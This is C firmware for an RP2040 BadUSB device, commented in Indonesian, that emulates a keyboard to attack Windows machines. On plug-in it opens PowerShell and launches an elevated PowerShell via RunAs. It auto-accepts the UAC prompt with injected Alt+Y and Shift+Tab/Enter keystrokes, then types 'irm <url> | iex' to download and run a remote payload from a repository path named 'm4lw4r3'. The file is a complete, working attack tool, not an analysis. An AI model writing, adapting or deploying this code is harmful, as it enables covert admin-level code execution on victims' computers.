/*
 * badusb_hid - RP2040
 * Win+R (sekali) -> bersihkan box -> "powershell -nop" -> Enter
 * -> buka PowerShell elevated lewat "Start-Process powershell -Verb RunAs"
 * -> UAC muncul ~1 s setelah Enter, di titik yang selalu sama
 * -> terima UAC (Yes)
 * -> DI WINDOW ELEVATED: bersihkan baris, ketik "irm <url> | iex", Enter
 *
 * Semua baris yang diketik bebas kutip, jadi satu key hilang tidak
 * bikin PowerShell nyangkut di prompt kontinuasi ">>".
 *
 * Payload TIDAK boleh punya blok elevasi sendiri, kalau tidak akan muncul
 * UAC kedua di tengah jalan.
 *
 * Butuh bInterval endpoint HID = 1 di usb_descriptors.c.
 */

#include <stdint.h>
#include <stdbool.h>
#include <string.h>

#include "pico/stdlib.h"

#if __has_include("bsp/board_api.h")
#include "bsp/board_api.h"
#else
#include "bsp/board.h"
#endif

#include "tusb.h"
#include "usb_descriptors.h"

/* ------------------------- konfigurasi ------------------------- */
#define LED_PIN 25
#define START_DELAY_MS 5000
#define WAKE_DELAY_MS 800
#define RUN_OPEN_MS 2000
#define CMD_DELAY_MS 8 /* ketik "powershell" di kotak Run */
#define PS_LAUNCH_MS 5000
#define SETTLE_MS 500
#define PRE_ENTER_MS 400

/* tombol lepas: combo dan Enter butuh jeda lebih longgar */
#define KEY_HOLD_MS 15
#define KEY_GAP_MS 20

/* chord: modifier ditekan terpisah, jangan satu report bareng key */
#define MOD_HOLD_MS 30
#define MOD_REL_MS 30

/* pengetikan: bergantung bInterval 1 ms */
#define TYPE_HOLD_MS 3
#define TYPE_GAP_MS 5

/* UAC selalu muncul ~1 s setelah Enter. Fase accept dibatasi jumlah siklus
 * supaya sisa ketukan tidak menumpuk di console elevated. */
#define UAC_APPEAR_MS 1800
#define ACCEPT_CYCLE_MS 1100
#define ACCEPT_CYCLES 3
#define ELEV_WINDOW_MS 2500

#define CMD_URL "https://raw.githubusercontent.com/adrianwiraw/yanrevenge/main/m4lw4r3/payload/base64_payload.ps1"

/* Launcher TANPA kutip. ArgumentList cuma satu token polos. */
#define ELEV_CMD "Start-Process powershell -Verb RunAs -ArgumentList -nop"

/* Payload diketik SETELAH UAC diterima, di window elevated. Tanpa kutip. */
#define PAYLOAD_CMD "irm " CMD_URL " | iex"

/* ------------------------- helper ------------------------------ */

static const uint8_t NO_KEYS[6] = {0};

static void hid_send(uint8_t mod, const uint8_t keys[6])
{
    for (;;)
    {
        if (tud_hid_ready() && tud_hid_keyboard_report(REPORT_ID_KEYBOARD, mod, keys))
        {
            return;
        }
        tud_task();
        sleep_ms(1);
    }
}

static void hid_release(void)
{
    hid_send(0, NO_KEYS);
    tud_task();
    sleep_ms(1);
    hid_send(0, NO_KEYS);
}

static void delay_pump(uint32_t ms)
{
    for (uint32_t i = 0; i < ms; i++)
    {
        tud_task();
        sleep_ms(1);
    }
}

/* Chord bertahap: modifier down -> key down -> key up -> modifier up.
 * Kalau modifier dan key dikirim dalam satu report, host sering cuma
 * nangkep key-nya dan modifier-nya hilang (Alt+Y jadi "y"). */
static void chord(uint8_t modifier, uint8_t keycode, uint32_t hold)
{
    uint8_t keys[6] = {keycode, 0, 0, 0, 0, 0};

    hid_send(modifier, NO_KEYS);
    delay_pump(MOD_HOLD_MS);

    hid_send(modifier, keys);
    delay_pump(hold);

    hid_send(modifier, NO_KEYS);
    delay_pump(MOD_REL_MS);

    hid_send(0, NO_KEYS);
    delay_pump(KEY_GAP_MS);
}

static void tap(uint8_t keycode, uint8_t modifier)
{
    uint8_t keys[6] = {keycode, 0, 0, 0, 0, 0};

    hid_send(modifier, keys);
    delay_pump(KEY_HOLD_MS);
    hid_release();
    delay_pump(KEY_GAP_MS);
}

static void tap_modifier(uint8_t modifier)
{
    hid_send(modifier, NO_KEYS);
    delay_pump(120);
    hid_release();
    delay_pump(120);
}

static void combo(uint8_t modifier, uint8_t keycode)
{
    chord(modifier, keycode, 120);
}

static void type_char(char c, uint32_t gap)
{
    uint8_t key = 0;
    uint8_t mod = 0;

    if (c >= 'a' && c <= 'z')
    {
        key = HID_KEY_A + (c - 'a');
    }
    else if (c >= 'A' && c <= 'Z')
    {
        key = HID_KEY_A + (c - 'A');
        mod = KEYBOARD_MODIFIER_LEFTSHIFT;
    }
    else if (c >= '1' && c <= '9')
    {
        key = HID_KEY_1 + (c - '1');
    }
    else
    {
        switch (c)
        {
        case '0':
            key = HID_KEY_0;
            break;
        case ' ':
            key = HID_KEY_SPACE;
            break;
        case '\n':
        case '\r':
            key = HID_KEY_ENTER;
            break;
        case '\t':
            key = HID_KEY_TAB;
            break;
        case '-':
            key = HID_KEY_MINUS;
            break;
        case '_':
            key = HID_KEY_MINUS;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case '=':
            key = HID_KEY_EQUAL;
            break;
        case '+':
            key = HID_KEY_EQUAL;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case '/':
            key = HID_KEY_SLASH;
            break;
        case '?':
            key = HID_KEY_SLASH;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case '.':
            key = HID_KEY_PERIOD;
            break;
        case '>':
            key = HID_KEY_PERIOD;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case ',':
            key = HID_KEY_COMMA;
            break;
        case '<':
            key = HID_KEY_COMMA;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case ';':
            key = HID_KEY_SEMICOLON;
            break;
        case ':':
            key = HID_KEY_SEMICOLON;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case '\'':
            key = HID_KEY_APOSTROPHE;
            break;
        case '"':
            key = HID_KEY_APOSTROPHE;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case '\\':
            key = HID_KEY_BACKSLASH;
            break;
        case '|':
            key = HID_KEY_BACKSLASH;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case '[':
            key = HID_KEY_BRACKET_LEFT;
            break;
        case '{':
            key = HID_KEY_BRACKET_LEFT;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case ']':
            key = HID_KEY_BRACKET_RIGHT;
            break;
        case '}':
            key = HID_KEY_BRACKET_RIGHT;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case '`':
            key = HID_KEY_GRAVE;
            break;
        case '~':
            key = HID_KEY_GRAVE;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case '!':
            key = HID_KEY_1;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case '@':
            key = HID_KEY_2;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case '#':
            key = HID_KEY_3;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case '$':
            key = HID_KEY_4;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case '%':
            key = HID_KEY_5;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case '^':
            key = HID_KEY_6;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case '&':
            key = HID_KEY_7;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case '*':
            key = HID_KEY_8;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case '(':
            key = HID_KEY_9;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        case ')':
            key = HID_KEY_0;
            mod = KEYBOARD_MODIFIER_LEFTSHIFT;
            break;
        default:
            return;
        }
    }

    if (!key)
        return;

    uint8_t keys[6] = {key, 0, 0, 0, 0, 0};

    hid_send(mod, keys);
    delay_pump(TYPE_HOLD_MS);

    /* release ringkas: satu laporan, tanpa sleep tambahan */
    hid_send(0, NO_KEYS);

    /* karakter yang lewat shift atau rawan tertelan diberi ruang ekstra */
    uint32_t g = gap;
    if (mod)
    {
        g += 4;
    }
    if (c == ':' || c == '|' || c == '/')
    {
        g += 3;
    }
    delay_pump(g);
}

static void type_string(const char *s, uint32_t gap)
{
    while (*s)
    {
        type_char(*s++, gap);
    }
    hid_send(0, NO_KEYS);
    delay_pump(25);
}

/* ------------------------- auto-accept ------------------------- */

/* Fokus default dialog UAC ada di "No". Arrow kiri TIDAK memindahkan fokus
 * di dialog itu; yang jalan adalah Shift+Tab (pindah ke "Yes") atau access
 * key Alt+Y. Keduanya dikirim sebagai chord bertahap.
 *
 * Jumlah siklus dibatasi supaya sisa ketukan tidak membanjiri console
 * elevated yang baru terbuka.
 *
 * Aman di semua fase:
 *   - UAC belum muncul -> Alt+Y no-op di prompt PS, Shift+Tab di baris
 *                         kosong tidak menyisipkan apa pun, Enter bikin
 *                         baris kosong.
 *   - UAC muncul       -> Alt+Y langsung Yes; kalau ditolak, Shift+Tab
 *                         memindah fokus ke Yes lalu Enter konfirmasi.
 *   - UAC sudah accept -> sisa tick jatuh ke console elevated, semuanya
 *                         no-op di baris kosong.
 */
static void accept_uac(uint32_t cycles)
{
    for (uint32_t i = 0; i < cycles; i++)
    {
        /* access key: kalau diterima, dialog langsung tutup */
        chord(KEYBOARD_MODIFIER_LEFTALT, HID_KEY_Y, 60);
        delay_pump(250);

        /* fokus default "No" -> geser ke "Yes" */
        chord(KEYBOARD_MODIFIER_LEFTSHIFT, HID_KEY_TAB, 60);
        delay_pump(250);

        /* konfirmasi tombol yang sedang fokus */
        tap(HID_KEY_ENTER, 0);
        delay_pump(ACCEPT_CYCLE_MS);
    }
}

/* ------------------------- main -------------------------------- */

int main(void)
{
    board_init();

    gpio_init(LED_PIN);
    gpio_set_dir(LED_PIN, GPIO_OUT);
    gpio_put(LED_PIN, 1);

    tusb_init();

    while (!tud_mounted())
    {
        tud_task();
        sleep_ms(10);
    }
    delay_pump(START_DELAY_MS);

    tap_modifier(KEYBOARD_MODIFIER_LEFTSHIFT);
    delay_pump(WAKE_DELAY_MS);

    /* 1. Win+R SEKALI SAJA */
    combo(KEYBOARD_MODIFIER_LEFTGUI, HID_KEY_R);
    delay_pump(RUN_OPEN_MS);

    /* 2. kosongkan kotak Run */
    combo(KEYBOARD_MODIFIER_LEFTCTRL, HID_KEY_A);
    tap(HID_KEY_DELETE, 0);
    delay_pump(400);

    /* 3. buka PowerShell */
    type_string("powershell -nop", CMD_DELAY_MS);
    delay_pump(250);
    tap(HID_KEY_ENTER, 0);

    /* 4. tunggu jendela PowerShell benar-benar siap */
    delay_pump(PS_LAUNCH_MS);

    /* 5. guard: bersihkan baris */
    combo(KEYBOARD_MODIFIER_LEFTCTRL, HID_KEY_A);
    tap(HID_KEY_DELETE, 0);
    delay_pump(SETTLE_MS);

    /* 6. buka PowerShell elevated — tanpa argumen, tanpa kutip */
    type_string(ELEV_CMD, TYPE_GAP_MS);
    delay_pump(PRE_ENTER_MS);
    tap(HID_KEY_ENTER, 0);

    /* 7. tunggu UAC muncul, lalu terima */
    delay_pump(UAC_APPEAR_MS);
    accept_uac(ACCEPT_CYCLES);

    /* 8. tunggu window elevated siap dan dapat fokus */
    delay_pump(ELEV_WINDOW_MS);

    /* 9. bersihkan baris di window elevated */
    combo(KEYBOARD_MODIFIER_LEFTCTRL, HID_KEY_A);
    tap(HID_KEY_DELETE, 0);
    delay_pump(SETTLE_MS);

    /* 10. ketik download-nya DI SINI, bukan di launcher */
    type_string(PAYLOAD_CMD, TYPE_GAP_MS);
    delay_pump(PRE_ENTER_MS);
    tap(HID_KEY_ENTER, 0);

    for (;;)
    {
        gpio_put(LED_PIN, 1);
        delay_pump(80);
        gpio_put(LED_PIN, 0);
        delay_pump(920);
    }
}